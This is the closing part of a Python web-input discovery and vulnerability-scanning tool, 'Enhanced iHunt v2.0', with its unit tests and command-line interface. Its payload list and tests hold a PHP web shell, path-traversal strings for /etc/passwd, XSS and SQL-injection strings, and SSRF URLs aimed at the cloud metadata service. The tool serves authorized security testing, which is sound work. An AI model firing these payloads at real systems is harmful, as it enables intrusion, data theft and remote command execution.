                '<?php system($_GET["cmd"]); ?>',
                '../../../etc/passwd',
                '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
                '<svg/onload=alert(1)>'
            ],
            'url': [
                'http://169.254.169.254/latest/meta-data/',
                'http://127.0.0.1:22',
                'javascript:alert(1)'
            ]
        }
        
        return payloads.get(param_type, payloads['text'])

# UNIT TESTS
class TestEnhancedIHunt(unittest.TestCase):
    """Comprehensive unit tests"""
    
    def setUp(self):
        """Set up test fixtures"""
        self.test_url = "http://testphp.vulnweb.com"
        self.test_html = '''
        <form action="/login.php" method="POST">
            <input type="text" name="uname" id="username">
            <input type="password" name="pass" class="hidden-field">
            <input type="hidden" name="csrf_token" value="abc123">
        </form>
        <script>
            const [search, setSearch] = useState('');
            fetch('/api/search', { method: 'POST', body: JSON.stringify({ query: search }) });
        </script>
        '''
        
        # Create temp config
        self.config_path = "/tmp/test_ihunt_config.ini"
        with open(self.config_path, 'w') as f:
            f.write("""
[DEFAULT]
rate_limit = 10
timeout = 5
max_retries = 2
log_level = DEBUG
database_dir = /tmp
wordlist_size = 10
""")
        
        # Mock authorization file
        self.auth_file = "/tmp/test_scope.json"
        with open(self.auth_file, 'w') as f:
            json.dump({"authorized_targets": ["testphp.vulnweb.com"]}, f)
    
    def tearDown(self):
        """Clean up test files"""
        try:
            os.unlink(self.config_path)
            os.unlink(self.auth_file)
            os.unlink("/tmp/on-the-go_testphp.vulnweb.com.db")
            os.unlink("/tmp/compliance_testphp.vulnweb.com.db")
        except:
            pass
    
    @patch('enhanced_ihunt_v2.requests.Session')
    def test_static_input_discovery(self, mock_session):
        """Test static HTML input extraction"""
        # Mock response
        mock_response = Mock()
        mock_response.status_code = 200
        mock_response.text = self.test_html
        mock_response.headers = {}
        
        mock_session_instance = Mock()
        mock_session_instance.request.return_value = mock_response
        mock_session_instance.get.return_value = mock_response
        
        # Create instance
        hunter = EnhancedIHunt(
            self.test_url,
            mode="on-the-go",
            auth_file=self.auth_file,
            config_path=self.config_path
        )
        hunter.session = mock_session_instance
        
        # Test static discovery
        inputs = hunter.discover_static(self.test_url, self.test_html)
        
        # Assertions
        self.assertEqual(len(inputs), 3)
        uname_input = [i for i in inputs if i['param_name'] == 'uname'][0]
        self.assertEqual(uname_input['param_type'], 'text')
        self.assertEqual(uname_input['visibility'], 'visible')
        
        # Test hidden field detection
        hidden_input = [i for i in inputs if i['param_name'] == 'csrf_token'][0]
        self.assertEqual(hidden_input['visibility'], 'type_hidden')
        self.assertEqual(hidden_input['confidence'], 1.0)
    
    def test_visibility_checking(self):
        """Test visibility detection logic"""
        hunter = EnhancedIHunt(
            self.test_url,
            mode="on-the-go",
            config_path=self.config_path
        )
        
        # Create mock element
        mock_elem = Mock()
        mock_elem.get = Mock(side_effect=lambda x, d=None: {
            'type': 'text',
            'style': 'display:none',
            'class': ['hidden-field']
        }.get(x, d))
        
        # Test CSS hidden
        self.assertEqual(hunter.check_visibility(mock_elem), 'css_hidden')
        
        # Test type hidden
        mock_elem.get = Mock(return_value='hidden')
        self.assertEqual(hunter.check_visibility(mock_elem), 'type_hidden')
    
    @patch('enhanced_ihunt_v2.requests.Session')
    def test_brute_force_detection(self, mock_session):
        """Test parameter brute-force with reflection detection"""
        # Mock responses
        def mock_response(url, **kwargs):
            response = Mock()
            if 'test' in url:
                response.status_code = 200
                response.text = "test_value found"
            else:
                response.status_code = 404
                response.text = "not found"
            return response
        
        mock_session_instance = Mock()
        mock_session_instance.request = Mock(side_effect=mock_response)
        
        hunter = EnhancedIHunt(
            self.test_url,
            mode="on-the-go",
            config_path=self.config_path
        )
        hunter.session = mock_session_instance
        
        inputs = hunter.bruteforce_params(self.test_url)
        
        # Should find 'test' parameter
        test_inputs = [i for i in inputs if i['param_name'] == 'test']
        self.assertTrue(len(test_inputs) > 0)
        self.assertEqual(test_inputs[0]['detection_method'], 'parameter_pollution')
    
    def test_authorization_validation(self):
        """Test authorization scope validation"""
        hunter = EnhancedIHunt(
            self.test_url,
            mode="compliance",
            auth_file=self.auth_file,
            config_path=self.config_path
        )
        
        # Authorized domain
        self.assertTrue(hunter.is_authorized("http://testphp.vulnweb.com"))
        
        # Unauthorized domain
        self.assertFalse(hunter.is_authorized("http://evil.com"))
        
        # Wildcard authorization
        hunter.authorized_targets = ["*.vulnweb.com"]
        self.assertTrue(hunter.is_authorized("http://testphp.vulnweb.com"))
    
    def test_framework_detection(self):
        """Test JavaScript framework detection"""
        hunter = EnhancedIHunt(
            self.test_url,
            mode="compliance",
            config_path=self.config_path
        )
        
        # Test React detection
        react_js = "import React from 'react'; function App() { const [state, setState] = useState(''); }"
        frameworks = hunter.detect_frameworks(react_js)
        self.assertIn('react', frameworks)
        
        # Test Vue detection
        vue_js = "new Vue({ el: '#app', data: { message: 'Hello' } })"
        frameworks = hunter.detect_frameworks(vue_js)
        self.assertIn('vue', frameworks)
        
        # Test jQuery detection
        jquery_js = "$(document).ready(function() { $('input').val('test'); });"
        frameworks = hunter.detect_frameworks(jquery_js)
        self.assertTrue(any('jquery' in f for f in frameworks))
    
    @patch('enhanced_ihunt_v2.requests.Session')
    def test_retry_mechanism(self, mock_session):
        """Test request retry on failure"""
        class MockAdapter:
            def __init__(self):
                self.call_count = 0
            
            def request(self, *args, **kwargs):
                self.call_count += 1
                if self.call_count < 3:
                    raise requests.exceptions.ConnectionError("Connection failed")
                response = Mock()
                response.status_code = 200
                response.text = "<html></html>"
                return response
        
        mock_adapter = MockAdapter()
        mock_session_instance = Mock()
        mock_session_instance.request = mock_adapter.request
        
        hunter = EnhancedIHunt(
            self.test_url,
            mode="on-the-go",
            config_path=self.config_path
        )
        hunter.session = mock_session_instance
        
        response = hunter.make_request(self.test_url)
        
        # Should have retried 3 times
        self.assertEqual(mock_adapter.call_count, 3)
        self.assertIsNotNone(response)
        self.assertEqual(response.status_code, 200)
    
    def test_payload_generation(self):
        """Test context-aware payload generation"""
        hunter = EnhancedIHunt(
            self.test_url,
            mode="on-the-go",
            config_path=self.config_path
        )
        
        # Text type payloads
        text_payloads = hunter.get_payloads_for_type('text')
        self.assertIn('<script>alert(document.domain)</script>', text_payloads)
        self.assertIn("' OR '1'='1", text_payloads)
        
        # Number type payloads
        number_payloads = hunter.get_payloads_for_type('number')
        self.assertIn('999999', number_payloads)
        self.assertIn('1 OR 1=1', number_payloads)
        
        # File type payloads
        file_payloads = hunter.get_payloads_for_type('file')
        self.assertIn('<?php system($_GET["cmd"]); ?>', file_payloads)
        self.assertIn('../../../etc/passwd', file_payloads)
    
    def test_database_operations(self):
        """Test database storage and retrieval"""
        hunter = EnhancedIHunt(
            self.test_url,
            mode="on-the-go",
            config_path=self.config_path
        )
        
        test_input = {
            'url': self.test_url,
            'param_name': 'test_param',
            'param_type': 'text',
            'source': 'test',
            'visibility': 'visible',
            'framework': 'none',
            'confidence': 0.9,
            'detection_method': 'test_method'
        }
        
        hunter.store_inputs_simple([test_input])
        
        # Verify storage
        c = hunter.db.cursor()
        c.execute('SELECT * FROM inputs WHERE param_name = ?', ('test_param',))
        result = c.fetchone()
        
        self.assertIsNotNone(result)
        self.assertEqual(result[2], 'test_param')  # param_name column
    
    def test_visibility_edge_cases(self):
        """Test edge cases in visibility detection"""
        hunter = EnhancedIHunt(
            self.test_url,
            mode="on-the-go",
            config_path=self.config_path
        )
        
        # Test opacity:0
        mock_elem = Mock()
        mock_elem.get = Mock(return_value='style="opacity:0;width:0;height:0"')
        self.assertEqual(hunter.check_visibility(mock_elem), 'dimension_hidden')
        
        # Test sr-only class
        mock_elem.get = Mock(side_effect=lambda x, d=None: {
            'class': ['sr-only'],
            'type': 'text'
        }.get(x, d))
        self.assertEqual(hunter.check_visibility(mock_elem), 'class_hidden')

def main():
    """Enhanced CLI with logging configuration"""
    parser = argparse.ArgumentParser(
        description="Enhanced iHunt v2.0 - Production-Ready Input Discovery",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # On-the-go mode (fast)
  python enhanced_ihunt_v2.py -u https://target.com --mode on-the-go
  
  # Compliance mode (audit)
  python enhanced_ihunt_v2.py -u https://target.com --mode compliance --auth scope.json
  
  # Export with custom threshold
  python enhanced_ihunt_v2.py -u https://target.com --export --threshold 0.9
  
  # Generate report from database
  python enhanced_ihunt_v2.py --report --mode compliance
  
  # Run unit tests
  python enhanced_ihunt_v2.py --test
        """
    )
    
    parser.add_argument('-u', '--url', help='Target URL')
    parser.add_argument('--mode', choices=['on-the-go', 'compliance'], default='on-the-go')
    parser.add_argument('--auth', default='scope.json', help='Authorization file (compliance mode)')
    parser.add_argument('--config', default='~/.ihunt/config.ini', help='Config file path')
    parser.add_argument('--export', action='store_true', help='Export for testing')
    parser.add_argument('--threshold', type=float, default=0.7, help='Export confidence threshold')
    parser.add_argument('--report', action='store_true', help='Generate report from DB')
    parser.add_argument('--test', action='store_true', help='Run unit tests')
    parser.add_argument('--verbose', '-v', action='store_true', help='Verbose logging')
    
    args = parser.parse_args()
    
    if args.test:
        print("🧪 Running unit tests...")
        unittest.main(argv=[''], exit=False, verbosity=2)
        return
    
    if args.report:
        # Generate report from existing DB
        hunter = EnhancedIHunt(
            "http://example.com",
            mode=args.mode,
            config_path=args.config
        )
        hunter.generate_report()
        return
    
    if not args.url:
        parser.error("URL required (unless using --report or --test)")
    
    # Set log level
    if args.verbose:
        os.environ['LOG_LEVEL'] = 'DEBUG'
    
    try:
        hunter = EnhancedIHunt(
            url=args.url,
            mode=args.mode,
            auth_file=args.auth,
            config_path=args.config
        )
        
        # Run discovery
        inputs = hunter.discover_all()
        
        # Export if requested
        if args.export:
            hunter.export_for_testing(threshold=args.threshold)
        
        # Generate report
        hunter.generate_report()
        
        # Termux notification (on-the-go mode)
        if args.mode == "on-the-go" and os.path.exists("/data/data/com.termux"):
            try:
                subprocess.run([
                    'termux-notification', '--title', 'iHunt v2.0 Complete',
                    '--content', f"Found {len(inputs)} inputs on {hunter.domain}"
                ], check=False, capture_output=True)
            except:
                pass
        
        hunter.logger.info(f"Scan completed successfully: {len(inputs)} inputs found")
        
    except Exception as e:
        print(f"❌ Fatal error: {e}")
        sys.exit(1)

if __name__ == '__main__':
    main()